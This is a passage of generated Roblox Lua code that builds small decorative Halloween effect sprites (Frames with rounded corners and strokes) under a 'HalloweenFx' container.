G.Frame_216.Position = UDim2.new(0, 276, 0, 66)
G.Frame_216.Size = UDim2.new(0, 18, 0, 14)
G.Frame_216.ZIndex = 2
G.Frame_216.Parent = G.HalloweenFx

-- Frame_217 (Frame)
G.Frame_217 = Instance.new("Frame")
G.Frame_217.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_217.BackgroundColor3 = Color3.fromRGB(7, 4, 11)
G.Frame_217.BorderSizePixel = 0
G.Frame_217.Position = UDim2.new(0, 3, 0, 3)
G.Frame_217.Rotation = 35
G.Frame_217.Size = UDim2.new(0, 8, 0, 1)
G.Frame_217.Parent = G.Frame_216

-- Frame_218 (Frame)
G.Frame_218 = Instance.new("Frame")
G.Frame_218.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_218.BackgroundColor3 = Color3.fromRGB(7, 4, 11)
G.Frame_218.BorderSizePixel = 0
G.Frame_218.Position = UDim2.new(0, 14, 0, 3)
G.Frame_218.Rotation = -35
G.Frame_218.Size = UDim2.new(0, 8, 0, 1)
G.Frame_218.Parent = G.Frame_216

-- Frame_219 (Frame)
G.Frame_219 = Instance.new("Frame")
G.Frame_219.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_219.BackgroundColor3 = Color3.fromRGB(7, 4, 11)
G.Frame_219.BorderSizePixel = 0
G.Frame_219.Position = UDim2.new(0, 3, 0, 5)
G.Frame_219.Rotation = 10
G.Frame_219.Size = UDim2.new(0, 8, 0, 1)
G.Frame_219.Parent = G.Frame_216

-- Frame_220 (Frame)
G.Frame_220 = Instance.new("Frame")
G.Frame_220.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_220.BackgroundColor3 = Color3.fromRGB(7, 4, 11)
G.Frame_220.BorderSizePixel = 0
G.Frame_220.Position = UDim2.new(0, 14, 0, 5)
G.Frame_220.Rotation = -10
G.Frame_220.Size = UDim2.new(0, 8, 0, 1)
G.Frame_220.Parent = G.Frame_216

-- Frame_221 (Frame)
G.Frame_221 = Instance.new("Frame")
G.Frame_221.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_221.BackgroundColor3 = Color3.fromRGB(7, 4, 11)
G.Frame_221.BorderSizePixel = 0
G.Frame_221.Position = UDim2.new(0, 3, 0, 7)
G.Frame_221.Rotation = -15
G.Frame_221.Size = UDim2.new(0, 8, 0, 1)
G.Frame_221.Parent = G.Frame_216

-- Frame_222 (Frame)
G.Frame_222 = Instance.new("Frame")
G.Frame_222.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_222.BackgroundColor3 = Color3.fromRGB(7, 4, 11)
G.Frame_222.BorderSizePixel = 0
G.Frame_222.Position = UDim2.new(0, 14, 0, 7)
G.Frame_222.Rotation = 15
G.Frame_222.Size = UDim2.new(0, 8, 0, 1)
G.Frame_222.Parent = G.Frame_216

-- Frame_223 (Frame)
G.Frame_223 = Instance.new("Frame")
G.Frame_223.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_223.BackgroundColor3 = Color3.fromRGB(7, 4, 11)
G.Frame_223.BorderSizePixel = 0
G.Frame_223.Position = UDim2.new(0, 3, 0, 9)
G.Frame_223.Rotation = -40
G.Frame_223.Size = UDim2.new(0, 8, 0, 1)
G.Frame_223.Parent = G.Frame_216

-- Frame_224 (Frame)
G.Frame_224 = Instance.new("Frame")
G.Frame_224.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_224.BackgroundColor3 = Color3.fromRGB(7, 4, 11)
G.Frame_224.BorderSizePixel = 0
G.Frame_224.Position = UDim2.new(0, 14, 0, 9)
G.Frame_224.Rotation = 40
G.Frame_224.Size = UDim2.new(0, 8, 0, 1)
G.Frame_224.Parent = G.Frame_216

-- Frame_225 (Frame)
G.Frame_225 = Instance.new("Frame")
G.Frame_225.AnchorPoint = Vector2.new(0.5, 0)
G.Frame_225.BackgroundColor3 = Color3.fromRGB(7, 4, 11)
G.Frame_225.BorderSizePixel = 0
G.Frame_225.Position = UDim2.new(0, 9, 0, 1)
G.Frame_225.Size = UDim2.new(0, 8, 0, 9)
G.Frame_225.ZIndex = 2
G.Frame_225.Parent = G.Frame_216

-- UICorner_166 (UICorner)
G.UICorner_166 = Instance.new("UICorner")
G.UICorner_166.CornerRadius = UDim.new(0, 9999)
G.UICorner_166.Parent = G.Frame_225

-- UIStroke_8 (UIStroke)
G.UIStroke_8 = Instance.new("UIStroke")
G.UIStroke_8.Color = Color3.fromRGB(214, 104, 36)
G.UIStroke_8.Transparency = 0.60000002384185791
G.UIStroke_8.Parent = G.Frame_225

-- Frame_226 (Frame)
G.Frame_226 = Instance.new("Frame")
G.Frame_226.BackgroundColor3 = Color3.fromRGB(116, 186, 96)
G.Frame_226.BorderSizePixel = 0
G.Frame_226.Position = UDim2.new(0, 6, 0, 3)
G.Frame_226.Size = UDim2.new(0, 1, 0, 1)
G.Frame_226.ZIndex = 3
G.Frame_226.Parent = G.Frame_216

-- UICorner_167 (UICorner)
G.UICorner_167 = Instance.new("UICorner")
G.UICorner_167.CornerRadius = UDim.new(0, 9999)
G.UICorner_167.Parent = G.Frame_226

-- Frame_227 (Frame)
G.Frame_227 = Instance.new("Frame")
G.Frame_227.BackgroundColor3 = Color3.fromRGB(116, 186, 96)
G.Frame_227.BorderSizePixel = 0
G.Frame_227.Position = UDim2.new(0, 9, 0, 3)
G.Frame_227.Size = UDim2.new(0, 1, 0, 1)
G.Frame_227.ZIndex = 3
G.Frame_227.Parent = G.Frame_216

-- UICorner_168 (UICorner)
G.UICorner_168 = Instance.new("UICorner")
G.UICorner_168.CornerRadius = UDim.new(0, 9999)
G.UICorner_168.Parent = G.Frame_227

-- Frame_228 (Frame)
G.Frame_228 = Instance.new("Frame")
G.Frame_228.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_228.BackgroundTransparency = 1
G.Frame_228.Size = UDim2.new(0, 15, 0, 7)
G.Frame_228.Visible = false
G.Frame_228.ZIndex = 6
G.Frame_228.Parent = G.HalloweenFx

-- Frame_229 (Frame)
G.Frame_229 = Instance.new("Frame")
G.Frame_229.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_229.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_229.BorderSizePixel = 0
G.Frame_229.Position = UDim2.new(0.5, 0, 0.55000001192092896, 0)
G.Frame_229.Size = UDim2.new(0, 3, 0, 4)
G.Frame_229.ZIndex = 2
G.Frame_229.Parent = G.Frame_228

-- UICorner_169 (UICorner)
G.UICorner_169 = Instance.new("UICorner")
G.UICorner_169.CornerRadius = UDim.new(0, 9999)
G.UICorner_169.Parent = G.Frame_229

-- Frame_230 (Frame)
G.Frame_230 = Instance.new("Frame")
G.Frame_230.AnchorPoint = Vector2.new(0.5, 1)
G.Frame_230.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_230.BorderSizePixel = 0
G.Frame_230.Position = UDim2.new(0.5, 0, 0.55000001192092896, -1)
G.Frame_230.Rotation = -18
G.Frame_230.Size = UDim2.new(0, 1, 0, 1)
G.Frame_230.ZIndex = 2
G.Frame_230.Parent = G.Frame_228

-- Frame_231 (Frame)
G.Frame_231 = Instance.new("Frame")
G.Frame_231.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_231.BackgroundTransparency = 1
G.Frame_231.Position = UDim2.new(0.5, 0, 0.5, 0)
G.Frame_231.Size = UDim2.new(0, 14, 0, 6)
G.Frame_231.Parent = G.Frame_228

-- Frame_232 (Frame)
G.Frame_232 = Instance.new("Frame")
G.Frame_232.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_232.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_232.BorderSizePixel = 0
G.Frame_232.Position = UDim2.new(0.5, -1, 0.5, 0)
G.Frame_232.Size = UDim2.new(0, 4, 0, 3)
G.Frame_232.Parent = G.Frame_231

-- UICorner_170 (UICorner)
G.UICorner_170 = Instance.new("UICorner")
G.UICorner_170.CornerRadius = UDim.new(0, 9999)
G.UICorner_170.Parent = G.Frame_232

-- Frame_233 (Frame)
G.Frame_233 = Instance.new("Frame")
G.Frame_233.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_233.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_233.BorderSizePixel = 0
G.Frame_233.Position = UDim2.new(0.5, -4, 0.5, 0)
G.Frame_233.Size = UDim2.new(0, 3, 0, 3)
G.Frame_233.Parent = G.Frame_231

-- UICorner_171 (UICorner)
G.UICorner_171 = Instance.new("UICorner")
G.UICorner_171.CornerRadius = UDim.new(0, 9999)
G.UICorner_171.Parent = G.Frame_233

-- Frame_234 (Frame)
G.Frame_234 = Instance.new("Frame")
G.Frame_234.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_234.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_234.BorderSizePixel = 0
G.Frame_234.Position = UDim2.new(0.5, -6, 0.5, -1)
G.Frame_234.Size = UDim2.new(0, 3, 0, 2)
G.Frame_234.Parent = G.Frame_231

-- UICorner_172 (UICorner)
G.UICorner_172 = Instance.new("UICorner")
G.UICorner_172.CornerRadius = UDim.new(0, 9999)
G.UICorner_172.Parent = G.Frame_234

-- Frame_235 (Frame)
G.Frame_235 = Instance.new("Frame")
G.Frame_235.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_235.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_235.BorderSizePixel = 0
G.Frame_235.Position = UDim2.new(0, 3, 0, 1)
G.Frame_235.Rotation = -165.96376037597656
G.Frame_235.Size = UDim2.new(0, 7, 0, 0)
G.Frame_235.Parent = G.Frame_231

-- Frame_236 (Frame)
G.Frame_236 = Instance.new("Frame")
G.Frame_236.AnchorPoint = Vector2.new(0.5, 1)
G.Frame_236.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_236.BorderSizePixel = 0
G.Frame_236.Position = UDim2.new(0.5, 0, 0.55000001192092896, -1)
G.Frame_236.Rotation = 18
G.Frame_236.Size = UDim2.new(0, 1, 0, 1)
G.Frame_236.ZIndex = 2
G.Frame_236.Parent = G.Frame_228

-- Frame_237 (Frame)
G.Frame_237 = Instance.new("Frame")
G.Frame_237.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_237.BackgroundTransparency = 1
G.Frame_237.Position = UDim2.new(0.5, 0, 0.5, 0)
G.Frame_237.Size = UDim2.new(0, 14, 0, 6)
G.Frame_237.Parent = G.Frame_228

-- Frame_238 (Frame)
G.Frame_238 = Instance.new("Frame")
G.Frame_238.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_238.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_238.BorderSizePixel = 0
G.Frame_238.Position = UDim2.new(0.5, 1, 0.5, 0)
G.Frame_238.Size = UDim2.new(0, 4, 0, 3)
G.Frame_238.Parent = G.Frame_237

-- UICorner_173 (UICorner)
G.UICorner_173 = Instance.new("UICorner")
G.UICorner_173.CornerRadius = UDim.new(0, 9999)
G.UICorner_173.Parent = G.Frame_238

-- Frame_239 (Frame)
G.Frame_239 = Instance.new("Frame")
G.Frame_239.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_239.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_239.BorderSizePixel = 0
G.Frame_239.Position = UDim2.new(0.5, 4, 0.5, 0)
G.Frame_239.Size = UDim2.new(0, 3, 0, 3)
G.Frame_239.Parent = G.Frame_237

-- UICorner_174 (UICorner)
G.UICorner_174 = Instance.new("UICorner")
G.UICorner_174.CornerRadius = UDim.new(0, 9999)
G.UICorner_174.Parent = G.Frame_239

-- Frame_240 (Frame)
G.Frame_240 = Instance.new("Frame")
G.Frame_240.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_240.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_240.BorderSizePixel = 0
G.Frame_240.Position = UDim2.new(0.5, 6, 0.5, -1)
G.Frame_240.Size = UDim2.new(0, 3, 0, 2)
G.Frame_240.Parent = G.Frame_237

-- UICorner_175 (UICorner)
G.UICorner_175 = Instance.new("UICorner")
G.UICorner_175.CornerRadius = UDim.new(0, 9999)
G.UICorner_175.Parent = G.Frame_240

-- Frame_241 (Frame)
G.Frame_241 = Instance.new("Frame")
G.Frame_241.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_241.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_241.BorderSizePixel = 0
G.Frame_241.Position = UDim2.new(0, 10, 0, 1)
G.Frame_241.Rotation = -14.036243438720703
G.Frame_241.Size = UDim2.new(0, 7, 0, 0)
G.Frame_241.Parent = G.Frame_237

-- Frame_242 (Frame)
G.Frame_242 = Instance.new("Frame")
G.Frame_242.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_242.BackgroundTransparency = 1
G.Frame_242.Size = UDim2.new(0, 17, 0, 8)
G.Frame_242.Visible = false
G.Frame_242.ZIndex = 6
G.Frame_242.Parent = G.HalloweenFx

-- Frame_243 (Frame)
G.Frame_243 = Instance.new("Frame")
G.Frame_243.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_243.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_243.BorderSizePixel = 0
G.Frame_243.Position = UDim2.new(0.5, 0, 0.55000001192092896, 0)
G.Frame_243.Size = UDim2.new(0, 3, 0, 5)
G.Frame_243.ZIndex = 2
G.Frame_243.Parent = G.Frame_242

-- UICorner_176 (UICorner)
G.UICorner_176 = Instance.new("UICorner")
G.UICorner_176.CornerRadius = UDim.new(0, 9999)
G.UICorner_176.Parent = G.Frame_243

-- Frame_244 (Frame)
G.Frame_244 = Instance.new("Frame")
G.Frame_244.AnchorPoint = Vector2.new(0.5, 1)
G.Frame_244.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_244.BorderSizePixel = 0
G.Frame_244.Position = UDim2.new(0.5, 0, 0.55000001192092896, -1)
G.Frame_244.Rotation = -18
G.Frame_244.Size = UDim2.new(0, 1, 0, 2)
G.Frame_244.ZIndex = 2
G.Frame_244.Parent = G.Frame_242

-- Frame_245 (Frame)
G.Frame_245 = Instance.new("Frame")
G.Frame_245.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_245.BackgroundTransparency = 1
G.Frame_245.Position = UDim2.new(0.5, 0, 0.5, 0)
G.Frame_245.Size = UDim2.new(0, 16, 0, 6)
G.Frame_245.Parent = G.Frame_242

-- Frame_246 (Frame)
G.Frame_246 = Instance.new("Frame")
G.Frame_246.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_246.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_246.BorderSizePixel = 0
G.Frame_246.Position = UDim2.new(0.5, -2, 0.5, 0)
G.Frame_246.Size = UDim2.new(0, 4, 0, 4)
G.Frame_246.Parent = G.Frame_245

-- UICorner_177 (UICorner)
G.UICorner_177 = Instance.new("UICorner")
G.UICorner_177.CornerRadius = UDim.new(0, 9999)
G.UICorner_177.Parent = G.Frame_246

-- Frame_247 (Frame)
G.Frame_247 = Instance.new("Frame")
G.Frame_247.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_247.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_247.BorderSizePixel = 0
G.Frame_247.Position = UDim2.new(0.5, -4, 0.5, 0)
G.Frame_247.Size = UDim2.new(0, 4, 0, 3)
G.Frame_247.Parent = G.Frame_245

-- UICorner_178 (UICorner)
G.UICorner_178 = Instance.new("UICorner")
G.UICorner_178.CornerRadius = UDim.new(0, 9999)
G.UICorner_178.Parent = G.Frame_247

-- Frame_248 (Frame)
G.Frame_248 = Instance.new("Frame")
G.Frame_248.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_248.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_248.BorderSizePixel = 0
G.Frame_248.Position = UDim2.new(0.5, -6, 0.5, -1)
G.Frame_248.Size = UDim2.new(0, 3, 0, 2)
G.Frame_248.Parent = G.Frame_245

-- UICorner_179 (UICorner)
G.UICorner_179 = Instance.new("UICorner")
G.UICorner_179.CornerRadius = UDim.new(0, 9999)
G.UICorner_179.Parent = G.Frame_248

-- Frame_249 (Frame)
G.Frame_249 = Instance.new("Frame")
G.Frame_249.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_249.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_249.BorderSizePixel = 0
G.Frame_249.Position = UDim2.new(0, 4, 0, 1)
G.Frame_249.Rotation = -165.96376037597656
G.Frame_249.Size = UDim2.new(0, 8, 0, 0)
G.Frame_249.Parent = G.Frame_245

-- Frame_250 (Frame)
G.Frame_250 = Instance.new("Frame")
G.Frame_250.AnchorPoint = Vector2.new(0.5, 1)
G.Frame_250.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_250.BorderSizePixel = 0
G.Frame_250.Position = UDim2.new(0.5, 0, 0.55000001192092896, -1)
G.Frame_250.Rotation = 18
G.Frame_250.Size = UDim2.new(0, 1, 0, 2)
G.Frame_250.ZIndex = 2
G.Frame_250.Parent = G.Frame_242

-- Frame_251 (Frame)
G.Frame_251 = Instance.new("Frame")
G.Frame_251.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_251.BackgroundTransparency = 1
G.Frame_251.Position = UDim2.new(0.5, 0, 0.5, 0)
G.Frame_251.Size = UDim2.new(0, 16, 0, 6)
G.Frame_251.Parent = G.Frame_242

-- Frame_252 (Frame)
G.Frame_252 = Instance.new("Frame")
G.Frame_252.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_252.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_252.BorderSizePixel = 0
G.Frame_252.Position = UDim2.new(0.5, 2, 0.5, 0)
G.Frame_252.Size = UDim2.new(0, 4, 0, 4)
G.Frame_252.Parent = G.Frame_251

-- UICorner_180 (UICorner)
G.UICorner_180 = Instance.new("UICorner")
G.UICorner_180.CornerRadius = UDim.new(0, 9999)
G.UICorner_180.Parent = G.Frame_252

-- Frame_253 (Frame)
G.Frame_253 = Instance.new("Frame")
G.Frame_253.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_253.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_253.BorderSizePixel = 0
G.Frame_253.Position = UDim2.new(0.5, 4, 0.5, 0)
G.Frame_253.Size = UDim2.new(0, 4, 0, 3)
G.Frame_253.Parent = G.Frame_251

-- UICorner_181 (UICorner)
G.UICorner_181 = Instance.new("UICorner")
G.UICorner_181.CornerRadius = UDim.new(0, 9999)
G.UICorner_181.Parent = G.Frame_253

-- Frame_254 (Frame)
G.Frame_254 = Instance.new("Frame")
G.Frame_254.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_254.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_254.BorderSizePixel = 0
G.Frame_254.Position = UDim2.new(0.5, 6, 0.5, -1)
G.Frame_254.Size = UDim2.new(0, 3, 0, 2)
G.Frame_254.Parent = G.Frame_251

-- UICorner_182 (UICorner)
G.UICorner_182 = Instance.new("UICorner")
G.UICorner_182.CornerRadius = UDim.new(0, 9999)
G.UICorner_182.Parent = G.Frame_254

-- Frame_255 (Frame)
G.Frame_255 = Instance.new("Frame")
G.Frame_255.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_255.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_255.BorderSizePixel = 0
G.Frame_255.Position = UDim2.new(0, 12, 0, 1)
G.Frame_255.Rotation = -14.036243438720703
G.Frame_255.Size = UDim2.new(0, 8, 0, 0)
G.Frame_255.Parent = G.Frame_251

-- Frame_256 (Frame)
G.Frame_256 = Instance.new("Frame")
G.Frame_256.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_256.BackgroundTransparency = 1
G.Frame_256.Size = UDim2.new(0, 19, 0, 9)
G.Frame_256.Visible = false
G.Frame_256.ZIndex = 6
G.Frame_256.Parent = G.HalloweenFx

-- Frame_257 (Frame)
G.Frame_257 = Instance.new("Frame")
G.Frame_257.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_257.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_257.BorderSizePixel = 0
G.Frame_257.Position = UDim2.new(0.5, 0, 0.55000001192092896, 0)
G.Frame_257.Size = UDim2.new(0, 3, 0, 5)
G.Frame_257.ZIndex = 2
G.Frame_257.Parent = G.Frame_256

-- UICorner_183 (UICorner)
G.UICorner_183 = Instance.new("UICorner")
G.UICorner_183.CornerRadius = UDim.new(0, 9999)
G.UICorner_183.Parent = G.Frame_257

-- Frame_258 (Frame)
G.Frame_258 = Instance.new("Frame")
G.Frame_258.AnchorPoint = Vector2.new(0.5, 1)
G.Frame_258.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_258.BorderSizePixel = 0
G.Frame_258.Position = UDim2.new(0.5, -1, 0.55000001192092896, -1)
G.Frame_258.Rotation = -18
G.Frame_258.Size = UDim2.new(0, 1, 0, 2)
G.Frame_258.ZIndex = 2
G.Frame_258.Parent = G.Frame_256

-- Frame_259 (Frame)
G.Frame_259 = Instance.new("Frame")
G.Frame_259.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_259.BackgroundTransparency = 1
G.Frame_259.Position = UDim2.new(0.5, 0, 0.5, 0)
G.Frame_259.Size = UDim2.new(0, 18, 0, 7)
G.Frame_259.Parent = G.Frame_256

-- Frame_260 (Frame)
G.Frame_260 = Instance.new("Frame")
G.Frame_260.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_260.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_260.BorderSizePixel = 0
G.Frame_260.Position = UDim2.new(0.5, -2, 0.5, 0)
G.Frame_260.Size = UDim2.new(0, 5, 0, 4)
G.Frame_260.Parent = G.Frame_259

-- UICorner_184 (UICorner)
G.UICorner_184 = Instance.new("UICorner")
G.UICorner_184.CornerRadius = UDim.new(0, 9999)
G.UICorner_184.Parent = G.Frame_260

-- Frame_261 (Frame)
G.Frame_261 = Instance.new("Frame")
G.Frame_261.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_261.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_261.BorderSizePixel = 0
G.Frame_261.Position = UDim2.new(0.5, -5, 0.5, 0)
G.Frame_261.Size = UDim2.new(0, 4, 0, 3)
G.Frame_261.Parent = G.Frame_259

-- UICorner_185 (UICorner)
G.UICorner_185 = Instance.new("UICorner")
G.UICorner_185.CornerRadius = UDim.new(0, 9999)
G.UICorner_185.Parent = G.Frame_261

-- Frame_262 (Frame)
G.Frame_262 = Instance.new("Frame")
G.Frame_262.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_262.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_262.BorderSizePixel = 0
G.Frame_262.Position = UDim2.new(0.5, -7, 0.5, -1)
G.Frame_262.Size = UDim2.new(0, 3, 0, 2)
G.Frame_262.Parent = G.Frame_259

-- UICorner_186 (UICorner)
G.UICorner_186 = Instance.new("UICorner")
G.UICorner_186.CornerRadius = UDim.new(0, 9999)
G.UICorner_186.Parent = G.Frame_262

-- Frame_263 (Frame)
G.Frame_263 = Instance.new("Frame")
G.Frame_263.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_263.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_263.BorderSizePixel = 0
G.Frame_263.Position = UDim2.new(0, 4, 0, 2)
G.Frame_263.Rotation = -165.96376037597656
G.Frame_263.Size = UDim2.new(0, 10, 0, 1)
G.Frame_263.Parent = G.Frame_259

-- Frame_264 (Frame)
G.Frame_264 = Instance.new("Frame")
G.Frame_264.AnchorPoint = Vector2.new(0.5, 1)
G.Frame_264.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_264.BorderSizePixel = 0
G.Frame_264.Position = UDim2.new(0.5, 1, 0.55000001192092896, -1)
G.Frame_264.Rotation = 18
G.Frame_264.Size = UDim2.new(0, 1, 0, 2)
G.Frame_264.ZIndex = 2
G.Frame_264.Parent = G.Frame_256

-- Frame_265 (Frame)
G.Frame_265 = Instance.new("Frame")
G.Frame_265.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_265.BackgroundTransparency = 1
G.Frame_265.Position = UDim2.new(0.5, 0, 0.5, 0)
G.Frame_265.Size = UDim2.new(0, 18, 0, 7)
G.Frame_265.Parent = G.Frame_256

-- Frame_266 (Frame)
G.Frame_266 = Instance.new("Frame")
G.Frame_266.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_266.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_266.BorderSizePixel = 0
G.Frame_266.Position = UDim2.new(0.5, 2, 0.5, 0)
G.Frame_266.Size = UDim2.new(0, 5, 0, 4)
G.Frame_266.Parent = G.Frame_265

-- UICorner_187 (UICorner)
G.UICorner_187 = Instance.new("UICorner")
G.UICorner_187.CornerRadius = UDim.new(0, 9999)
G.UICorner_187.Parent = G.Frame_266

-- Frame_267 (Frame)
G.Frame_267 = Instance.new("Frame")
G.Frame_267.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_267.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_267.BorderSizePixel = 0
G.Frame_267.Position = UDim2.new(0.5, 5, 0.5, 0)
G.Frame_267.Size = UDim2.new(0, 4, 0, 3)
G.Frame_267.Parent = G.Frame_265

-- UICorner_188 (UICorner)
G.UICorner_188 = Instance.new("UICorner")
G.UICorner_188.CornerRadius = UDim.new(0, 9999)
G.UICorner_188.Parent = G.Frame_267

-- Frame_268 (Frame)
G.Frame_268 = Instance.new("Frame")
G.Frame_268.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_268.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_268.BorderSizePixel = 0
G.Frame_268.Position = UDim2.new(0.5, 7, 0.5, -1)
G.Frame_268.Size = UDim2.new(0, 3, 0, 2)
G.Frame_268.Parent = G.Frame_265

-- UICorner_189 (UICorner)
G.UICorner_189 = Instance.new("UICorner")
G.UICorner_189.CornerRadius = UDim.new(0, 9999)
G.UICorner_189.Parent = G.Frame_268

-- Frame_269 (Frame)
G.Frame_269 = Instance.new("Frame")
G.Frame_269.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_269.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_269.BorderSizePixel = 0
G.Frame_269.Position = UDim2.new(0, 13, 0, 2)
G.Frame_269.Rotation = -14.036243438720703
G.Frame_269.Size = UDim2.new(0, 10, 0, 1)
G.Frame_269.Parent = G.Frame_265

-- Frame_270 (Frame)
G.Frame_270 = Instance.new("Frame")
G.Frame_270.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_270.BackgroundTransparency = 1
G.Frame_270.Size = UDim2.new(0, 12, 0, 5)
G.Frame_270.Visible = false
G.Frame_270.ZIndex = 6
G.Frame_270.Parent = G.HalloweenFx

-- Frame_271 (Frame)
G.Frame_271 = Instance.new("Frame")
G.Frame_271.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_271.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_271.BorderSizePixel = 0
G.Frame_271.Position = UDim2.new(0.5, 0, 0.55000001192092896, 0)
G.Frame_271.Size = UDim2.new(0, 2, 0, 3)
G.Frame_271.ZIndex = 2
G.Frame_271.Parent = G.Frame_270

-- UICorner_190 (UICorner)
G.UICorner_190 = Instance.new("UICorner")
G.UICorner_190.CornerRadius = UDim.new(0, 9999)
G.UICorner_190.Parent = G.Frame_271

-- Frame_272 (Frame)
G.Frame_272 = Instance.new("Frame")
G.Frame_272.AnchorPoint = Vector2.new(0.5, 1)
G.Frame_272.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_272.BorderSizePixel = 0
G.Frame_272.Position = UDim2.new(0.5, 0, 0.55000001192092896, -1)
G.Frame_272.Rotation = -18
G.Frame_272.Size = UDim2.new(0, 0, 0, 1)
G.Frame_272.ZIndex = 2
G.Frame_272.Parent = G.Frame_270

-- Frame_273 (Frame)
G.Frame_273 = Instance.new("Frame")
G.Frame_273.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_273.BackgroundTransparency = 1
G.Frame_273.Position = UDim2.new(0.5, 0, 0.5, 0)
G.Frame_273.Size = UDim2.new(0, 11, 0, 5)
G.Frame_273.Parent = G.Frame_270

-- Frame_274 (Frame)
G.Frame_274 = Instance.new("Frame")
G.Frame_274.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_274.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_274.BorderSizePixel = 0
G.Frame_274.Position = UDim2.new(0.5, -1, 0.5, 0)
G.Frame_274.Size = UDim2.new(0, 3, 0, 2)
G.Frame_274.Parent = G.Frame_273

-- UICorner_191 (UICorner)
G.UICorner_191 = Instance.new("UICorner")
G.UICorner_191.CornerRadius = UDim.new(0, 9999)
G.UICorner_191.Parent = G.Frame_274

-- Frame_275 (Frame)
G.Frame_275 = Instance.new("Frame")
G.Frame_275.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_275.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_275.BorderSizePixel = 0
G.Frame_275.Position = UDim2.new(0.5, -3, 0.5, 0)
G.Frame_275.Size = UDim2.new(0, 2, 0, 2)
G.Frame_275.Parent = G.Frame_273

-- UICorner_192 (UICorner)
G.UICorner_192 = Instance.new("UICorner")
G.UICorner_192.CornerRadius = UDim.new(0, 9999)
G.UICorner_192.Parent = G.Frame_275

-- Frame_276 (Frame)
